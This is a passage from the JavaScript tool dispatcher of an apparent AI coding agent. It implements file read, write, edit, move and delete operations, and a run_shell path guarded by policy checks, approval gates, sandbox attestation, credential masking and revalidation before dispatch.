                  const offset = (prefix.match(/\n/g) || []).length + 1;
                  const column = charOffset - prefix.lastIndexOf("\n");
                  return readPage({ ...args, offset, column, limit: 2000 });
                },
              )
            : readPage(args);
        };
        page = await withFileReadDeadline(
          readPageWithinBudget,
          signal,
          readFileAccess?.remainingMs,
        );
      } catch (error) {
        throwIfAborted(signal);
        if (
          !["CC_READ_FILE_TIMEOUT", "CC_TEXT_FILE_ENCODING"].includes(
            error?.code,
          )
        )
          throw error;
        return attachDescriptor({ code: error.code, error: error.message });
      }
      observeReadEncoding(filePath, page);
      readFileLoopGuard?.completeSearchRead?.(filePath, args, page);
      return attachDescriptor(
        await _withSubtreeInstructions(
          page,
          filePath,
          cwd,
          subtreeInstructionScope,
        ),
      );
    }

    case "write_file": {
      const sinkDenial = guardExactFileMutationScope(
        name,
        args,
        { fileMutationScope },
        cwd,
      );
      if (sinkDenial) return attachDescriptor(sinkDenial);
      const filePath = path.resolve(cwd, args.path);
      const dir = path.dirname(filePath);
      // Overwriting an existing file: refuse if it changed on disk since the
      // agent last observed it (external concurrent edit).
      if (fs.existsSync(filePath)) {
        const stale = _checkFileFreshness(filePath);
        if (stale) return attachDescriptor({ error: stale });
        const denied = checkOverwriteEncoding(filePath);
        if (denied) return attachDescriptor(denied);
      }
      if (!fileMutationScope && !fs.existsSync(dir)) {
        fs.mkdirSync(dir, { recursive: true });
      }
      const wrote = fileMutationScope
        ? await writeFileVerifiedWithinExactScope(
            fileMutationScope,
            args.path,
            args.content,
            cwd,
            signal,
          )
        : writeFileVerified(filePath, args.content);
      if (wrote.error) return attachDescriptor(wrote);
      recordVerifiedWrite(filePath, readFileLoopGuard, fileMutationScope);
      return attachDescriptor(
        await _withSubtreeInstructions(
          await _withPostEditDiagnostics(
            { success: true, path: filePath, size: wrote.size },
            filePath,
            cwd,
            additionalDirectories,
            managedCheckpoint || hermeticExecution,
            args.content,
            readFileLoopGuard,
          ),
          filePath,
          cwd,
          subtreeInstructionScope,
        ),
      );
    }

    case "delete_file": {
      if (!args.path) {
        return attachDescriptor({ error: "path is required" });
      }
      const filePath = path.resolve(cwd, args.path);
      if (!fs.existsSync(filePath)) {
        return attachDescriptor({ error: `File not found: ${filePath}` });
      }
      if (fs.lstatSync(filePath).isDirectory()) {
        return attachDescriptor({
          error: `Refusing to delete a directory: ${filePath}`,
        });
      }
      const stale = _checkFileFreshness(filePath);
      if (stale) return attachDescriptor({ error: stale });
      fs.unlinkSync(filePath);
      _fileObservedMtimes.delete(filePath);
      return attachDescriptor({
        success: true,
        path: filePath,
        operation: "delete",
      });
    }

    case "move_file": {
      if (!args.path || !args.target_path) {
        return attachDescriptor({
          error: "path and target_path are required",
        });
      }
      const filePath = path.resolve(cwd, args.path);
      const targetPath = path.resolve(cwd, args.target_path);
      if (filePath === targetPath) {
        return attachDescriptor({
          error: "Source and target paths are the same",
        });
      }
      if (!fs.existsSync(filePath)) {
        return attachDescriptor({ error: `File not found: ${filePath}` });
      }
      if (fs.lstatSync(filePath).isDirectory()) {
        return attachDescriptor({
          error: `Refusing to move a directory: ${filePath}`,
        });
      }
      if (fs.existsSync(targetPath)) {
        return attachDescriptor({
          error: `Move target already exists: ${targetPath}`,
        });
      }
      const targetDir = path.dirname(targetPath);
      if (!fs.existsSync(targetDir) || !fs.statSync(targetDir).isDirectory()) {
        return attachDescriptor({
          error: `Move target directory not found: ${targetDir}`,
        });
      }
      const stale = _checkFileFreshness(filePath);
      if (stale) return attachDescriptor({ error: stale });
      fs.renameSync(filePath, targetPath);
      _fileObservedMtimes.delete(filePath);
      _recordFileObservation(targetPath);
      return attachDescriptor(
        await _withSubtreeInstructions(
          await _withPostEditDiagnostics(
            {
              success: true,
              path: filePath,
              targetPath,
              operation: "rename",
            },
            targetPath,
            cwd,
            additionalDirectories,
            managedCheckpoint,
          ),
          targetPath,
          cwd,
          subtreeInstructionScope,
        ),
      );
    }

    case "notebook_edit": {
      const filePath = path.resolve(cwd, args.path);
      if (!fs.existsSync(filePath)) {
        return attachDescriptor({ error: `Notebook not found: ${filePath}` });
      }
      const decoded = readUtf8ForEdit(filePath);
      if (decoded.error) return attachDescriptor(decoded);
      const original = decoded.content;
      const res = editNotebookCell(original, args);
      if (res.error) return attachDescriptor({ error: res.error });
      const wrote = writeFileVerified(filePath, res.text);
      if (wrote.error) return attachDescriptor({ error: wrote.error });
      return attachDescriptor({
        success: true,
        path: filePath,
        size: wrote.size,
        summary: res.summary,
        cellId: res.cellId,
      });
    }

    case "edit_file": {
      const sinkDenial = guardExactFileMutationScope(
        name,
        args,
        { fileMutationScope },
        cwd,
      );
      if (sinkDenial) return attachDescriptor(sinkDenial);
      const filePath = path.resolve(cwd, args.path);
      if (!fs.existsSync(filePath)) {
        return attachDescriptor({ error: `File not found: ${filePath}` });
      }
      if (typeof args.old_string !== "string" || args.old_string === "") {
        return attachDescriptor({
          error: "old_string must be a non-empty string",
        });
      }
      if (typeof args.new_string !== "string") {
        return attachDescriptor({ error: "new_string must be a string" });
      }
      const staleEdit = _checkFileFreshness(filePath);
      if (staleEdit) return attachDescriptor({ error: staleEdit });
      const decoded = readUtf8ForEdit(filePath);
      if (decoded.error) return attachDescriptor(decoded);
      const content = decoded.content;
      const replaceAll = args.replace_all === true;
      const { count, newContent } = applyLiteralEdit(
        content,
        args.old_string,
        args.new_string,
        replaceAll,
      );
      if (count === 0) {
        // Idempotent replay (P0-2 "Diff Apply 内容哈希"): a resumed edit whose
        // old_string is already gone but whose new_string is present already
        // landed. Report a no-op success (NO write occurs — zero data risk)
        // rather than a misleading "not found" error, so a recovered worker
        // doesn't get stuck re-issuing an edit that already happened.
        const replay = classifyEditReplay({
          content,
          oldString: args.old_string,
          newString: args.new_string,
        });
        if (replay === EDIT_REPLAY.ALREADY_APPLIED) {
          return attachDescriptor({
            success: true,
            path: filePath,
            alreadyApplied: true,
            idempotencyKey: editIdempotencyKey({
              path: args.path,
              oldString: args.old_string,
              newString: args.new_string,
              replaceAll,
            }),
            note: "edit already applied (new_string present, old_string absent) — no change made",
          });
        }
        return attachDescriptor({
          error: "old_string not found in file",
          ...literalEditFailure(
            readFileLoopGuard,
            filePath,
            content,
            args.old_string,
            count,
          ),
        });
      }
      // Require a UNIQUE match (Claude-Code Edit parity) — replacing the first
      // of several identical strings silently edits the wrong occurrence.
      if (count > 1 && !replaceAll) {
        return attachDescriptor({
          error: `old_string is not unique — it appears ${count} times. Add surrounding context so it matches exactly one occurrence, or pass replace_all:true to change all of them.`,
          occurrences: count,
          ...literalEditFailure(
            readFileLoopGuard,
            filePath,
            content,
            args.old_string,
            count,
          ),
        });
      }
      if (args.old_string === args.new_string) {
        return attachDescriptor({
          success: true,
          path: filePath,
          changed: false,
          mutationPerformed: false,
          replaced: 0,
          note: "old_string and new_string are identical. The file is unchanged.",
        });
      }
      const wrote = fileMutationScope
        ? await writeFileVerifiedWithinExactScope(
            fileMutationScope,
            args.path,
            newContent,
            cwd,
            signal,
          )
        : writeFileVerified(filePath, newContent);
      if (wrote.error) return attachDescriptor(wrote);
      recordVerifiedWrite(filePath, readFileLoopGuard, fileMutationScope, {
        content,
        oldString: args.old_string,
      });
      return attachDescriptor(
        await _withSubtreeInstructions(
          await _withPostEditDiagnostics(
            {
              success: true,
              path: filePath,
              size: wrote.size,
              replaced: replaceAll ? count : 1,
            },
            filePath,
            cwd,
            additionalDirectories,
            managedCheckpoint || hermeticExecution,
            newContent,
            readFileLoopGuard,
          ),
          filePath,
          cwd,
          subtreeInstructionScope,
        ),
      );
    }

    case "edit_file_hashed": {
      const sinkDenial = guardExactFileMutationScope(
        name,
        args,
        { fileMutationScope },
        cwd,
      );
      if (sinkDenial) return attachDescriptor(sinkDenial);
      // Hash-anchored edit (v5.0.2.9, inspired by oh-my-openagent).
      // Reference a line by its content hash rather than line number or
      // exact string — robust against whitespace drift and concurrent edits.
      const filePath = path.resolve(cwd, args.path);
      if (!fs.existsSync(filePath)) {
        return attachDescriptor({ error: `File not found: ${filePath}` });
      }
      if (!args.anchor_hash || typeof args.anchor_hash !== "string") {
        return attachDescriptor({
          error: "anchor_hash is required",
          hint: "Read the file with hashed:true to get line hashes",
        });
      }
      if (typeof args.new_line !== "string") {
        return attachDescriptor({ error: "new_line must be a string" });
      }
      const staleHashed = _checkFileFreshness(filePath);
      if (staleHashed) return attachDescriptor({ error: staleHashed });
      const decoded = readUtf8ForEdit(filePath);
      if (decoded.error) return attachDescriptor(decoded);
      const original = decoded.content;
      const result = replaceByHash(original, {
        anchorHash: args.anchor_hash,
        expectedLine: args.expected_line,
        newLine: args.new_line,
      });
      if (!result.success) {
        // Self-healing hint: include a fresh annotated snippet when possible
        const snippet =
          result.error === "ambiguous_anchor" && result.matches?.[0]
            ? snippetAround(original, result.matches[0].lineNumber - 1)
            : null;
        const expectedContent = result.current ?? args.expected_line;
        const expectedIndex =
          typeof expectedContent === "string"
            ? original
                .split(/\r?\n/)
                .findIndex((line) => line.trim() === expectedContent.trim())
            : -1;
        const recoveryRead = ["hash_mismatch", "content_mismatch"].includes(
          result.error,
        )
          ? {
              path: filePath,
              hashed: true,
              offset: Math.max(1, expectedIndex - 3 + 1),
              limit: 80,
            }
          : null;
        return attachDescriptor({
          error: result.error,
          message: result.message,
          hint: recoveryRead
            ? "Call read_file with the exact recoveryRead arguments (hashed:true) to refresh the anchors, then retry the edit using the returned hash. This bounded refresh is available once during loop recovery; do not restart broad reading."
            : result.hint,
          ...(recoveryRead && { recoveryRead }),
          ...(result.matches && { matches: result.matches }),
          ...(result.current && { current: result.current }),
          ...(result.expected && { expected: result.expected }),
          ...(snippet && { current_snippet: snippet }),
        });
      }
      const wrote = fileMutationScope
        ? await writeFileVerifiedWithinExactScope(
            fileMutationScope,
            args.path,
            result.content,
            cwd,
            signal,
          )
        : writeFileVerified(filePath, result.content);
      if (wrote.error) return attachDescriptor(wrote);
      recordVerifiedWrite(filePath, readFileLoopGuard, fileMutationScope);
      return attachDescriptor(
        await _withSubtreeInstructions(
          await _withPostEditDiagnostics(
            {
              success: true,
              path: filePath,
              size: wrote.size,
              lineNumber: result.lineNumber,
              previousContent: result.previousContent,
            },
            filePath,
            cwd,
            additionalDirectories,
            managedCheckpoint || hermeticExecution,
            result.content,
            readFileLoopGuard,
          ),
          filePath,
          cwd,
          subtreeInstructionScope,
        ),
      );
    }

    case "run_shell": {
      // Bound the declared run_shell data once. Approval and dispatch never
      // observe later mutation of the caller-owned tool arguments.
      args = Object.isFrozen(args) ? args : snapshotShellExecutionArgs(args);
      if (args.run_in_background === true) {
        const refusal = ephemeralWorktreeConsumerRefusal("Background shell");
        if (refusal) return attachDescriptor(refusal);
      }
      const shellPolicyOpts = Object.freeze({
        ...(shellPolicyOverrides
          ? { overrideRuleIds: Object.freeze([...shellPolicyOverrides]) }
          : {}),
        ...(classifyAllShell ? { classifyAllShell: true } : {}),
      });
      let shellPolicy = evaluateShellCommandPolicy(
        args.command,
        shellPolicyOpts,
      );
      if (unattendedActionPolicy?.unattended === true) {
        const unattendedVerdict = evaluateUnattendedShellAction(args.command, {
          ...unattendedActionPolicy,
          attended: false,
        });
        if (!unattendedVerdict.allow) {
          const deleteDenied =
            shellPolicy.allowed === false &&
            shellPolicy.ruleId === "dangerous-delete";
          return attachDescriptor({
            error: deleteDenied
              ? `[Shell Policy] ${shellPolicy.reason} Use a non-destructive approach.`
              : `[Unattended Action] ${unattendedVerdict.reason}; shell command was not run.`,
            ...(deleteDenied ? { shellCommandPolicy: shellPolicy } : {}),
            unattendedAction: {
              actionClass: unattendedVerdict.actionClass || null,
              ...unattendedVerdict,
            },
            policy: { decision: "deny", via: "unattended-action-policy" },
          });
        }
      }

      // Layer-by-layer explanation chain for a blocked command: which layers
      // were consulted and what each said (settings rules → shell policy →
      // approval gate). Attached to denial results so `/permissions denials`
      // and `cc permissions recent` can explain WHY, not just THAT.
      const buildPermissionChain = (gated) => {
        const chain = [
          {
            layer: "settings-rules",
            outcome:
              settingsVerdict?.decision || (ruleAllowed ? "allow" : "no-match"),
            rule: settingsVerdict?.rule || null,
          },
          {
            layer: "shell-policy",
            outcome: shellPolicy?.decision || null,
            rule: shellPolicy?.ruleId || null,
            reason: shellPolicy?.reason || null,
          },
        ];
        // A hard shell-policy deny returns before the gate is consulted
        // (via === "shell-policy") — no approval-gate layer to explain then.
        if (gated && gated.via !== "shell-policy") {
          chain.push({
            layer: "approval-gate",
            outcome: gated.decision,
            via: gated.via || null,
            policy: gated.policy || null,
            riskLevel: gated.riskLevel || null,
            rule: gated.gateRule || null,
            reason: gated.gateReason || null,
          });
        }
        return chain;
      };
      const override = getRuntimeToolDescriptorByCommand(args.command);
      let approvalOutcome = null;
      let approvalAuthorization = null;
      let approvalAuthorizationContext = null;
      let approvalGateResult = null;
      // A settings `allow` rule (ruleAllowed) pre-authorizes: skip the
      // ApprovalGate tier confirm, but still run the hard shell-policy denylist
      // below so an allow rule can never re-enable a blocked unsafe command.
      const requestShellApproval = async (operationArgs) => {
        await shellDispatchPolicyAuthority?.revalidate?.();
        if (!ruleAllowed) {
          const approvalPolicyVersion = `${shellDispatchPolicyAuthority?.policyVersion || "cc-shell-policy-authority/v1:unobserved"}:shell:${shellPolicy.decision}:${shellPolicy.ruleId || "none"}`;
          const gated = await evaluateShellCommandWithApproval({
            command: args.command,
            args: operationArgs,
            sessionId,
            approvalGate,
            shellPolicyOptions: shellPolicyOpts,
            workspace: args.cwd || cwd,
            policyEnv: shellParentEnvironment,
            policyVersion: approvalPolicyVersion,
            deferSideEffects: true,
          });
          approvalGateResult = gated;
          shellPolicy = gated.shellPolicy;
          approvalOutcome = {
            decision: gated.decision,
            via: gated.via,
            riskLevel: gated.riskLevel,
            policy: gated.policy,
          };
          approvalAuthorization = gated.authorization;
          approvalAuthorizationContext = gated.authorizationContext;
          if (!gated.allowed) {
            // Make a policy denial ACTIONABLE for the model (Claude-Code 2.1.193
            // "denial reasons to transcripts"): tell it this won't change on
            // retry and to involve the user, so it stops re-issuing the same
            // blocked command (which otherwise just burns turns + tokens).
            const tierLabel =
              typeof gated.policy === "string" ? `"${gated.policy}" ` : "";
            return attachDescriptor(
              {
                error:
                  gated.via === "shell-policy"
                    ? `[Shell Policy] ${gated.reason} This command is blocked by policy and will not run — do not retry it; find another approach.`
                    : `[ApprovalGate] command denied by the ${tierLabel}approval policy (via ${gated.via}). Retrying the same command will not help — it needs user approval. Tell the user (they can run it themselves, approve it, or relax the policy) and continue with other work.`,
                shellCommandPolicy: shellPolicy,
                approval: approvalOutcome,
                permissionChain: buildPermissionChain(gated),
              },
              override || runtimeDescriptor,
            );
          }
        } else {
          shellPolicy = evaluateShellCommandPolicy(
            args.command,
            shellPolicyOpts,
          );
          if (!shellPolicy.allowed) {
            return attachDescriptor(
              {
                error: `[Shell Policy] ${shellPolicy.reason} This command is blocked by policy and will not run — do not retry it; find another approach.`,
                shellCommandPolicy: shellPolicy,
                permissionChain: buildPermissionChain(null),
              },
              override || runtimeDescriptor,
            );
          }
        }
        return null;
      };

      // P1 #8 Windows/PowerShell first-class: per-call args.shell or the
      // configured settings `shell.windowsDefault` may route this command
      // through PowerShell via explicit argv (`powershell.exe -NoProfile
      // [-ExecutionPolicy <p>] -Command <cmd>`). The unconfigured path keeps
      // the historical default shell byte-identical (useDefaultShell=true).
      const { resolveShellInvocation } =
        await import("../lib/shell-selector.cjs");
      let shellInv = resolveShellInvocation({
        command: args.command,
        requested: args.shell,
        cwd: args.cwd || cwd,
      });
      const shellMeta = shellInv.useDefaultShell
        ? shellInv.note
          ? { shell_note: shellInv.note }
          : {}
        : { shell: shellInv.kind };

      // Policy-bearing plugin bins never enter PATH. Their declared alias is
      // accepted only as one direct command: resolve it to literal argv, attest
      // the exact target, then give Broker an absolute command with shell:false.
      // Resolver failures for a matching strict alias are terminal — falling
      // back to a shell would bypass target identity and manifest requirements.
      let pluginBinInvocation = null;
      let pluginBinRuntime = null;
      let pluginBinSandboxPolicy = null;
      let pluginBinSandboxExecutionContract = null;
      const backgroundPlatform =
        typeof _backgroundProcessDeps.platform === "function"
          ? _backgroundProcessDeps.platform()
          : process.platform;
      try {
        const pluginBin = await import("../lib/plugin-runtime/bin.js");
        pluginBinRuntime = pluginBin;
        pluginBinSandboxPolicy = collectWorkspacePluginBinSandboxPolicy(
          pluginBin,
          cwd,
          args.cwd || cwd,
        );
        pluginBinInvocation = pluginBin.resolvePluginBinInvocation(
          args.command,
          {
            cwd,
            commandCwd: args.cwd || cwd,
          },
        );
        if (pluginBinInvocation?.sandboxPolicy) {
          pluginBinSandboxPolicy = pluginBin.pinPluginBinSandboxPolicy(
            {
              requiredBoundaries: [
                ...(pluginBinSandboxPolicy?.requiredBoundaries || []),
                ...(pluginBinInvocation.sandboxPolicy.requiredBoundaries || []),
              ],
            },
            { cwd },
          );
          if (
            pluginBinInvocation.runtime === "native" &&
            backgroundPlatform !== "linux"
          ) {
            const unsupportedNativeError = new Error(
              `strict native Plugin bins require the Linux descriptor-bound ELF loader closure; ${backgroundPlatform} native loading is unsupported`,
            );
            unsupportedNativeError.code =
              "ERR_PLUGIN_NATIVE_SANDBOX_PLATFORM_UNSUPPORTED";
            unsupportedNativeError.pluginBinFailClosed = true;
            throw unsupportedNativeError;
          }
          if (
            backgroundPlatform === "linux" ||
            (backgroundPlatform === "win32" &&
              pluginBinInvocation.runtime === "node")
          ) {
            try {
              pluginBinSandboxExecutionContract =
                pluginBin.createPluginSandboxExecutionContract(
                  pluginBinInvocation,
                  { sync: args.run_in_background !== true },
                );
            } catch (error) {
              if (error?.pluginBinFailClosed) throw error;
              const contractError = new Error(
                `plugin sandbox execution contract could not be created: ${error.message}`,
              );
              contractError.code = "ERR_PLUGIN_SANDBOX_CONTRACT_UNATTESTED";
              contractError.pluginBinFailClosed = true;
              throw contractError;
            }
          }
        }
      } catch (err) {
        if (err?.pluginBinFailClosed) {
          const policyVia =
            err.code === "ERR_PLUGIN_BIN_DISCOVERY_FAILED"
              ? "plugin-bin-pinned-sandbox-policy"
              : "plugin-bin-direct-invocation";
          return attachDescriptor(
            {
              error: `[Plugin bin] ${err.message}`,
              policy: {
                decision: "deny",
                via: policyVia,
                reason: err.code || "plugin_bin_resolution_failed",
              },
              shellCommandPolicy: shellPolicy,
              approval: approvalOutcome,
            },
            override || runtimeDescriptor,
          );
        }
        pluginBinInvocation = null;
      }
      const processOrigin = pluginBinInvocation
        ? "plugin:bin"
        : "tool:run_shell";
      let processProvenance = {
        ...(pluginBinInvocation
          ? {
              pluginId: pluginBinInvocation.pluginId,
              pluginVersion: pluginBinInvocation.pluginVersion,
              pluginSource: pluginBinInvocation.pluginSource,
              pluginExecutableIdentity: pluginBinInvocation.executableIdentity,
            }
          : {}),
        ...(pluginBinSandboxPolicy
          ? { sandboxPolicy: pluginBinSandboxPolicy }
          : {}),
        ...(pluginBinSandboxExecutionContract
          ? {
              sandboxExecutionContract: pluginBinSandboxExecutionContract,
            }
          : {}),
      };
      const pluginBinResult = pluginBinInvocation
        ? {
            plugin_bin: {
              plugin: pluginBinInvocation.pluginId,
              version: pluginBinInvocation.pluginVersion,
              name: pluginBinInvocation.binName,
              target: pluginBinInvocation.binPath,
              runtime: pluginBinInvocation.runtime,
              sha256: pluginBinInvocation.executableIdentity.sha256,
              identity_attested: true,
              launch_identity_reattested: false,
              direct_argv: true,
            },
          }
        : {};

      // Snapshot process-derived execution inputs before confirmation. The
      // descriptor carries only an opaque, secret-free environment reference;
      // the actual child environment remains in this invocation-local closure.
      const shellParentEnvironment = Object.freeze({ ...process.env });
      const agentIdentityEnvironment = Object.freeze({
        CLAUDECODE: "1",
        ...(sessionId
          ? {
              CC_SESSION_ID: String(sessionId),
              CLAUDE_CODE_SESSION_ID: String(sessionId),
            }
          : {}),
      });
      const credentialProxyResult = applyCredentialProxy(
        {
          ...shellParentEnvironment,
          ...agentIdentityEnvironment,
        },
        { env: shellParentEnvironment },
      );
      const shellChildEnvironment = carryInheritedWindowsPath(
        process.env,
        Object.freeze({ ...credentialProxyResult.env }),
      );
      const sandboxChildEnvironment = agentIdentityEnvironment;
      const shellExecutionDescriptor = createShellExecutionDescriptor({
        args,
        workspace: args.cwd || cwd,
        shellInvocation: shellInv,
        pluginInvocation: pluginBinInvocation,
        pluginSandboxPolicy: pluginBinSandboxPolicy,
        pluginSandboxExecutionContract: pluginBinSandboxExecutionContract,
        sandbox,
        environmentRef: {
          id: `run-shell-env:${randomUUID()}`,
          inheritance: sandbox ? "sandbox-minimal" : "host-snapshot",
          credentialProxy: credentialProxyResult.enabled === true,
          maskedNames: Object.freeze([...credentialProxyResult.masked]),
        },
      });
      // From here onward the descriptor itself is the tool-argument snapshot.
      args = shellExecutionDescriptor;
      shellInv = shellExecutionDescriptor.execution.shell;
      const shellSandbox = shellExecutionDescriptor.execution.sandbox;
      const executionPlugin = shellExecutionDescriptor.execution.plugin;
      const approvedPluginProjection = executionPlugin
        ? canonicalPolicyAuthorityData(executionPlugin)
        : null;
      const approvedWorkspacePluginPolicy = canonicalPolicyAuthorityData(
        pluginBinSandboxPolicy,
      );
      const approvedPluginInvocationAuthority = pluginBinInvocation
        ? canonicalPolicyAuthorityData(
            projectPluginBinInvocationAuthority(pluginBinInvocation),
          )
        : null;
      const refreshPluginBinExecution = () => {
        if (!executionPlugin) return;
        if (!pluginBinRuntime) {
          const error = new Error(
            "Plugin bin runtime is unavailable during launch revalidation",
          );
          error.code = "ERR_PLUGIN_BIN_DISCOVERY_FAILED";
          error.pluginBinFailClosed = true;
          throw error;
        }
        const freshInvocation = pluginBinRuntime.resolvePluginBinInvocation(
          shellExecutionDescriptor.command,
          {
            cwd,
            commandCwd: shellExecutionDescriptor.cwd || cwd,
            failClosed: true,
          },
        );
        if (!freshInvocation) {
          const error = new Error(
            "Approved plugin bin alias is no longer available",
          );
          error.code = "ERR_PLUGIN_BIN_LAUNCH_AUTHORITY_CHANGED";
          error.pluginBinFailClosed = true;
          throw error;
        }
        if (
          canonicalPolicyAuthorityData(
            projectPluginBinInvocationAuthority(freshInvocation),
          ) !== approvedPluginInvocationAuthority
        ) {
          const error = new Error(
            "Plugin bin manifest, trust, alias, or sandbox authority changed after approval",
          );
          error.code = "ERR_PLUGIN_BIN_LAUNCH_AUTHORITY_CHANGED";
          error.pluginBinFailClosed = true;
          throw error;
        }
        let freshPolicy = collectWorkspacePluginBinSandboxPolicy(
          pluginBinRuntime,
          cwd,
          shellExecutionDescriptor.cwd || cwd,
        );
        if (freshInvocation.sandboxPolicy) {
          freshPolicy = pluginBinRuntime.pinPluginBinSandboxPolicy(
            {
              requiredBoundaries: [
                ...(freshPolicy?.requiredBoundaries || []),
                ...(freshInvocation.sandboxPolicy.requiredBoundaries || []),
              ],
            },
            { cwd },
          );
        }
        let freshContract = null;
        if (
          freshInvocation.sandboxPolicy &&
          (backgroundPlatform === "linux" ||
            (backgroundPlatform === "win32" &&
              freshInvocation.runtime === "node"))
        ) {
          freshContract = pluginBinRuntime.createPluginSandboxExecutionContract(
            freshInvocation,
            { sync: shellExecutionDescriptor.run_in_background !== true },
          );
        }
        const freshProjection = createShellExecutionDescriptor({
          args: shellExecutionDescriptor,
          workspace: shellExecutionDescriptor.execution.workspace,
          shellInvocation: shellExecutionDescriptor.execution.shell,
          pluginInvocation: freshInvocation,
          pluginSandboxPolicy: freshPolicy,
          pluginSandboxExecutionContract: freshContract,
          sandbox: shellExecutionDescriptor.execution.sandbox,
          environmentRef: shellExecutionDescriptor.execution.environment,
        }).execution.plugin;
        if (
          canonicalPolicyAuthorityData(freshProjection) !==
          approvedPluginProjection
        ) {
          const error = new Error(
            "Plugin bin manifest, trust, alias, or sandbox authority changed after approval",
          );
          error.code = "ERR_PLUGIN_BIN_LAUNCH_AUTHORITY_CHANGED";
          error.pluginBinFailClosed = true;
          throw error;
        }
        pluginBinInvocation = freshInvocation;
        pluginBinSandboxPolicy = freshPolicy;
        pluginBinSandboxExecutionContract = freshContract;
        processProvenance = {
          pluginId: freshInvocation.pluginId,
          pluginVersion: freshInvocation.pluginVersion,
          pluginSource: freshInvocation.pluginSource,
          pluginExecutableIdentity: freshInvocation.executableIdentity,
          ...(freshPolicy ? { sandboxPolicy: freshPolicy } : {}),
          ...(freshContract ? { sandboxExecutionContract: freshContract } : {}),
        };
      };
      const refreshPluginExecutionAuthority = () => {
        if (executionPlugin) {
          refreshPluginBinExecution();
          return;
        }
        if (!pluginBinRuntime) return;
        const freshPolicy = collectWorkspacePluginBinSandboxPolicy(
          pluginBinRuntime,
          cwd,
          shellExecutionDescriptor.cwd || cwd,
        );
        if (
          canonicalPolicyAuthorityData(freshPolicy) !==
          approvedWorkspacePluginPolicy
        ) {
          const error = new Error(
            "Workspace plugin sandbox authority changed after approval",
          );
          error.code = "ERR_PLUGIN_BIN_LAUNCH_AUTHORITY_CHANGED";
          error.pluginBinFailClosed = true;
          throw error;
        }
        pluginBinSandboxPolicy = freshPolicy;
        processProvenance = freshPolicy ? { sandboxPolicy: freshPolicy } : {};
      };

      const approvalDenial = await requestShellApproval(
        shellExecutionDescriptor,
      );
      if (approvalDenial) return approvalDenial;

      const createShellProcessAuditContext = () => {
        const authorization = approvalOutcome || {
          decision: "allow",
          via: ruleAllowed ? "settings-rule" : "shell-policy",
          riskLevel: null,
          policy: null,
        };
        const policyDigest = createHash("sha256")
          .update(
            JSON.stringify({
              authorityVersion:
                shellDispatchPolicyAuthority?.policyVersion || null,
              shellDecision: shellPolicy.decision || null,
              shellRuleId: shellPolicy.ruleId || null,
              authorization,
            }),
            "utf8",
          )
          .digest("hex");
        return Object.freeze({
          actor: "agent",
          sessionId: sessionId ? String(sessionId) : null,
          authorization: Object.freeze({ ...authorization }),
          policyDigest,
        });
      };
      const shellProcessAuditRedactArgIndexes = () => {
        const auditArgs = pluginBinInvocation
          ? executionPlugin?.argv
          : shellInv.useDefaultShell
            ? []
            : shellInv.argv;
        return Array.isArray(auditArgs)
          ? auditArgs.map((_, index) => index)
          : [];
      };

      let shellDispatchAdmitted = false;
      const admitShellDispatch = async () => {
        if (shellDispatchAdmitted) {
          throw new Error("Shell dispatch authorization was already consumed");
        }
        await shellDispatchPolicyAuthority?.revalidate?.();
        refreshPluginExecutionAuthority();
        const revalidated = evaluateShellCommandPolicy(
          shellExecutionDescriptor.command,
          shellPolicyOpts,
        );
        if (
          !revalidated.allowed ||
          revalidated.decision !== shellPolicy.decision ||
          (revalidated.ruleId || null) !== (shellPolicy.ruleId || null)
        ) {
          const error = new Error(
            "Shell policy changed after approval; command dispatch was denied",
          );
          error.code = "ERR_SHELL_POLICY_REVALIDATION_FAILED";
          throw error;
        }
        if (approvalAuthorization) {
          if (typeof approvalGate?.consumeAuthorization !== "function") {
            throw new Error(
              "Remote shell approval cannot be consumed by this ApprovalGate",
            );
          }
          await approvalGate.consumeAuthorization(
            approvalAuthorization,
            approvalAuthorizationContext,
          );
          approvalAuthorization = null;
        }
        await shellDispatchPolicyAuthority?.revalidate?.();
        refreshPluginExecutionAuthority();
        const finalPolicy = evaluateShellCommandPolicy(
          shellExecutionDescriptor.command,
          shellPolicyOpts,
        );
        if (
          !finalPolicy.allowed ||
          finalPolicy.decision !== shellPolicy.decision ||
          (finalPolicy.ruleId || null) !== (shellPolicy.ruleId || null)
        ) {
          const error = new Error(
            "Shell policy changed while authorization was consumed; command dispatch was denied",
          );
          error.code = "ERR_SHELL_POLICY_REVALIDATION_FAILED";
          throw error;
        }
        // Auditing is intentionally committed only after durable authorization
        // consumption and immediately before the first external side effect.
        commitShellApprovalSideEffects(approvalGateResult);
        if (pluginBinInvocation) {
          pluginBinResult.plugin_bin.launch_identity_reattested = true;
        }
        shellDispatchAdmitted = true;
      };

      // Background: spawn, register, return a task_id immediately. The agent
      // polls output + completion via check_shell. No timeout — that's the whole
      // point of backgrounding (builds, test suites, dev servers).
      if (args.run_in_background === true) {
        if (shellSandbox) {
          return attachDescriptor({
            error:
              "[Sandbox] Background shell tasks are not supported in the ephemeral sandbox. Run in the foreground or explicitly disable --sandbox.",
            policy: { decision: "deny", via: "sandbox" },
          });
        }
        const pinnedBackgroundBoundaries = [
          ...(pluginBinSandboxPolicy?.requiredBoundaries || []),
        ];
        const hasPinnedBackgroundPolicy = pinnedBackgroundBoundaries.length > 0;
        const linuxGenericStrongBackground =
          backgroundPlatform === "linux" &&
          !pluginBinInvocation &&
          pinnedBackgroundBoundaries.some(
            (boundary) => boundary === "filesystem" || boundary === "network",
          );
        const linuxDirectPluginStrongBackground =
          backgroundPlatform === "linux" &&
          pluginBinInvocation !== null &&
          pluginBinSandboxExecutionContract !== null &&
          pinnedBackgroundBoundaries.some(
            (boundary) => boundary === "filesystem" || boundary === "network",
          );
        if (
          hasPinnedBackgroundPolicy &&
          (backgroundPlatform === "win32" ||
            (backgroundPlatform === "linux" &&
              !linuxGenericStrongBackground &&
              !linuxDirectPluginStrongBackground))
        ) {
          return attachDescriptor({
            error:
              "[Plugin bin] The current strong plugin boundary supports foreground execution only; background execution is fail-closed until Broker-owned process-tree teardown is available.",
            policy: {
              decision: "deny",
              via: "plugin-bin-pinned-sandbox-policy",
              reason: "background_execution_unsupported",
            },
            ...pluginBinResult,
            shellCommandPolicy: shellPolicy,
            approval: approvalOutcome,
          });
        }
        let linuxGenericBackgroundLaunch = null;
        if (linuxGenericStrongBackground) {
          const { workspaceRoot, workingDirectory } =
            resolveBackgroundShellWorkspacePaths(
              cwd,
              args.cwd,
              pluginBinSandboxPolicy,
            );
          const file = "/bin/sh";
          const launchArgs = ["-c", args.command];
          const options = {
            cwd: workingDirectory,
            shell: false,
            windowsHide: true,
            env: shellChildEnvironment,
            detached: false,
            origin: "tool:run_shell",
            policy: "allow",
